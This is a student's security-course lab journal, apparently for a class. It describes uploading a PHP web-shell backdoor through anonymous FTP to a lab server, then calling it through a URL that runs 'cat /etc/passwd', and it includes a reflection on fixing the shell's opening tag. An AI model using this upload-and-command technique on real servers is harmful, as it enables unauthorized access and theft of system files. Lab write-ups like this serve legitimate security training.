##### Deliverable 1: 

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/e63fe575-0827-498e-9fa6-9bd0eaa9b0c5)

To do this I used the file: mayotte_backdoor3.php

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/1b7a192e-b85e-48aa-a3b9-06ef34ce7975)

* `ftp anonymous@10.0.5.25`
* `cd upload`
* `lcd [path to local directory that the backdoor lives in]`
* should see the file after running an `ls`:

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/c6e48ea4-7d5e-4296-bae1-641a60d67a8b)

Then I opened a firefox browser and searched: `http://10.0.5.25/upload/mayotte_backdoor3.php?cmd=cat+/etc/passwd`

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/cee578f7-8f10-4daf-9cdb-c4e3cf3f6b30)

Then I opened WireShark and used a port 80 capture filter and was able to follow the tcp stream and find the contents: 

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/74d80e12-7b39-40ab-836e-c49e96ffc744)

##### Deliverable 2: 



##### Deliverable 3: 

##### Deliverable 4: 

###### Reflection: 

I ran into a hiccup in part 1. I was trying to run the `cat+/etc/passwd` on 10.0.5.25 but kept receiving the file contents of mayotte_backdoor rather than the file actually executing.
 
The file: 

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/78d0bd53-7b54-4f63-90d9-2630283786cf)

The issue was that I was missing `php` after the `<?` at the start of the file. Once I changed this and ran this file it worked. 